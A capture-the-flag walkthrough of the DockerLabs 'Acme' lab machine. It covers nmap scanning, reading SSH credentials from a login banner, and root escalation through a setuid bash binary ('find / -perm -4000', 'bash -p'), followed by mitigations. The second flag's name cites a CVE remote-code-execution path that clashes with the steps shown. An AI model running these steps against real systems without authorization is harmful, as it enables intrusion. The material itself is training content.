# 🐳 DockerLabs - Acme


# 📌 General information

| Machine | Difficulty | Author  | Target IP  | Category               |
| ------- | ---------- | ------- | ---------- | ---------------------- |
| Acme    | Very easy  | mikisbd | 172.17.0.2 | Service: ssh (22 port) |

![[acme/Acme.png]]


# 🎯 Objective

Identify exposed services, detect vulnerabilities, gain access to the target system and obtain the flags.


# 🛠️ Tools

- ***ping***: Connectivity and range check
- ***nmap***: Port and services scanning, recognition and alternative ssh brute force attack
- ***hydra***: ssh brute force attacks
- ***curl***: Web requests
- ***find***: Search for files and its permissions


# 🔌 Ports

| Port | Service |
| ---- | ------- |
| 22   | ssh     |


# 📡 Network scan with ***nmap***

```bash
nmap -sn 172.17.0.0/24
```

![[acme/img_1.png]]


# 📡 Connectivity with ***ping***

```bash
ping -c4 172.17.0.2
```

![[acme/img_2.png]]


# 🩻 Scanning target using ***nmap***

```bash
nmap -Pn -sS -sV -sC -O 172.17.0.2
```

![[acme/img_3.png]]


# 🌐 Requesting web page content

```bash
curl -I http://172.17.0.2
```

Headers

```
HTTP/1.1 200 OK  
Date: Sun, 20 Dec 2026 23:24:03 GMT  
Server: Apache/2.4.52 (Ubuntu)  
X-Notice: Connect via SSH to view system access banner  
Last-Modified: Thu, 27 Aug 2026 16:42:46 GMT  
ETag: "1169-65a0a0687cd80"  
Accept-Ranges: bytes  
Content-Length: 4457  
Vary: Accept-Encoding  
Content-Type: text/html
```

```bash
curl -i http://172.17.0.2
```

Content

```html
<!DOCTYPE html>  
<html lang="es">  
<head>  
   <meta charset="UTF-8">  
   <meta name="viewport" content="width=device-width, initial-scale=1.0">  
   <title>ACME Corporation - Portal en Mantenimiento</title>  
   <style>  
       :root {  
           --bg: #0b1120;  
           --card-bg: #1e293b;  
           --text: #f8fafc;  
           --text-muted: #94a3b8;  
           --primary: #38bdf8;  
           --warning: #f59e0b;  
           --code-bg: #020617;  
           --border: #334155;  
       }  
       body {  
           font-family: 'Segoe UI', system-ui, -apple-system, sans-serif;  
           background-color: var(--bg);  
           color: var(--text);  
           margin: 0;  
           display: flex;  
           align-items: center;  
           justify-content: center;  
           min-height: 100vh;  
           padding: 1.5rem;  
       }  
       .container {  
           max-width: 680px;  
           width: 100%;  
           background: var(--card-bg);  
           border-radius: 12px;  
           box-shadow: 0 20px 25px -5px rgba(0, 0, 0, 0.5), 0 8px 10px -6px rgba(0, 0, 0, 0.4);  
           border: 1px solid var(--border);  
           padding: 2.5rem;  
       }  
       .header {  
           display: flex;  
           align-items: center;  
           gap: 1rem;  
           margin-bottom: 1.5rem;  
       }  
       .badge {  
           background: rgba(245, 158, 11, 0.15);  
           color: var(--warning);  
           border: 1px solid rgba(245, 158, 11, 0.3);  
           padding: 0.35rem 0.85rem;  
           border-radius: 9999px;  
           font-size: 0.85rem;  
           font-weight: 600;  
           text-transform: uppercase;  
           letter-spacing: 0.05em;  
       }  
       h1 {  
           font-size: 1.75rem;  
           font-weight: 700;  
           margin: 0 0 0.5rem 0;  
           color: var(--text);  
       }  
       p {  
           color: var(--text-muted);  
           line-height: 1.6;  
           margin: 0 0 1.25rem 0;  
       }  
       .alert-box {  
           background: rgba(56, 189, 248, 0.1);  
           border-left: 4px solid var(--primary);  
           padding: 1.25rem;  
           border-radius: 0 8px 8px 0;  
           margin-bottom: 1.5rem;  
       }  
       .alert-title {  
           color: var(--primary);  
           font-weight: 600;  
           margin-bottom: 0.5rem;  
           display: flex;  
           align-items: center;  
           gap: 0.5rem;  
       }  
       .instruction-box {  
           background: var(--code-bg);  
           border: 1px solid var(--border);  
           border-radius: 8px;  
           padding: 1rem 1.25rem;  
           margin-top: 1rem;  
           font-family: 'Courier New', Courier, monospace;  
           color: #cbd5e1;  
       }  
       .cmd-hint {  
           color: #4ade80;  
       }  
       .footer {  
           margin-top: 2rem;  
           padding-top: 1.25rem;  
           border-top: 1px solid var(--border);  
           font-size: 0.85rem;  
           color: var(--text-muted);  
           text-align: center;  
       }  
   </style>  
</head>  
<body>  
   <div class="container">  
       <div class="header">  
           <span class="badge">Modo Mantenimiento</span>  
       </div>  
       <h1>ACME Infrastructure Portal</h1>  
       <p>El portal web corporativo principal se encuentra temporalmente fuera de línea debido a tareas de migración y audit  
oría de seguridad en la red interna.</p>  
          
       <div class="alert-box">  
           <div class="alert-title">  
               ℹ AVISO DE ACCESO Y ADMINISTRACIÓN  
           </div>  
           <p style="margin: 0; color: #cbd5e1; font-size: 0.95rem;">  
               El acceso a las consolas de gestión se realiza exclusivamente mediante el servicio SSH.  
               <strong>Pruebe a conectarse por SSH con cualquier usuario para consultar el aviso y las notificaciones del si  
stema con las instrucciones de acceso.</strong>  
           </p>  
           <div class="instruction-box">  
               <code>$ ssh <span class="cmd-hint">cualquier_usuario</span>@&lt;IP_OBJETIVO&gt;</code>  
           </div>  
       </div>  
  
       <p style="font-size: 0.9rem;">  
           <em>El servidor SSH emitirá automáticamente el banner de bienvenida del nodo con el protocolo de mantenimiento.</  
em>  
       </p>  
  
       <div class="footer">  
           ACME Security & DevOps Team &bull; Servidor Ubuntu 22.04 LTS &bull; Nodo Bastión  
       </div>  
   </div>  
</body>  
</html>
```

nmap found a .txt file in the server as well, its content is

```
================================================================================  
MEMORANDO DE MIGRACION DE INFRAESTRUCTURA - ACME CORP  
================================================================================  
Estado: Migracion interna activa  
Aviso: El acceso a este servidor se canaliza por SSH (puerto 22).  
Consulte el banner de conexion de SSH para obtener las instrucciones del nodo.  
================================================================================
```

Web page

![[acme/img_4.png]]


# 🔗 SSH connection

Based on the web page information, we can connect using any username

![[acme/img_5.png]]

When we tried to connect, we saw a banner that displayed a valid username and password

![[acme/img_6.png]]

But root access hasn’t been obtained yet

![[acme/img_7.png]]

But we can obtain the first ***flag*** for this user

# 🚩 First flag obtained

![[acme/img_8.png]]

```
FLAG{nmap_recon_ssh_foothold_7a9f24e1}
```


# 📈 Privilege escalation

Checking the root permissions with `sudo -l`, but there's not access to execute the `sudo` command

![[acme/img_9.png]]

so let's check another way to find root permissions using the `find` command

```bash
find / -perm -4000 2>/dev/null
```

![[acme/img_10.png]]

And the `/usr/bin/bash` binary is able to run due to the `setuid` bit

so the `/bin/bash` file can be executed with root permissions using

```bash
/usr/bin/bash -p
```

with the above command, we can enter to a bash session with privileged permission

![[acme/img_11.png]]

# 🚩 Second flag obtained

With the latest access we can obtain the ***flag*** for root user

![[acme/img_12.png]]

```
FLAG{wp2shell_cve_2026_63030_core_rce_root_99d10c8b}
```


# 🔑 Key points

- Vulnerable ssh panel
- Sensitive information in the web page
- Insufficient care about permission bits on system files


# ☠️ Impact

- Full system compromise
- Root level access obtained


# 🔐 Mitigation

- Take care about information on web sites
- Take care on what the ssh banner shows, or remove the banner in this case, the banner is configured here

![[acme/img_13.png]]

and the file /etc/issue.net contains the user credentials

- Take care about the permission bits on system files to avoid these type of vulnerabilities


# 📜 Conclusion

Target machine exploited successfully

1. Identify opened ports
2. Exploring and scanning for vulnerabilities on open ports and web pages
3. Remote access using credentials shwon in ssh banner
4. Full access obtained searching for files with the `setuid` bit

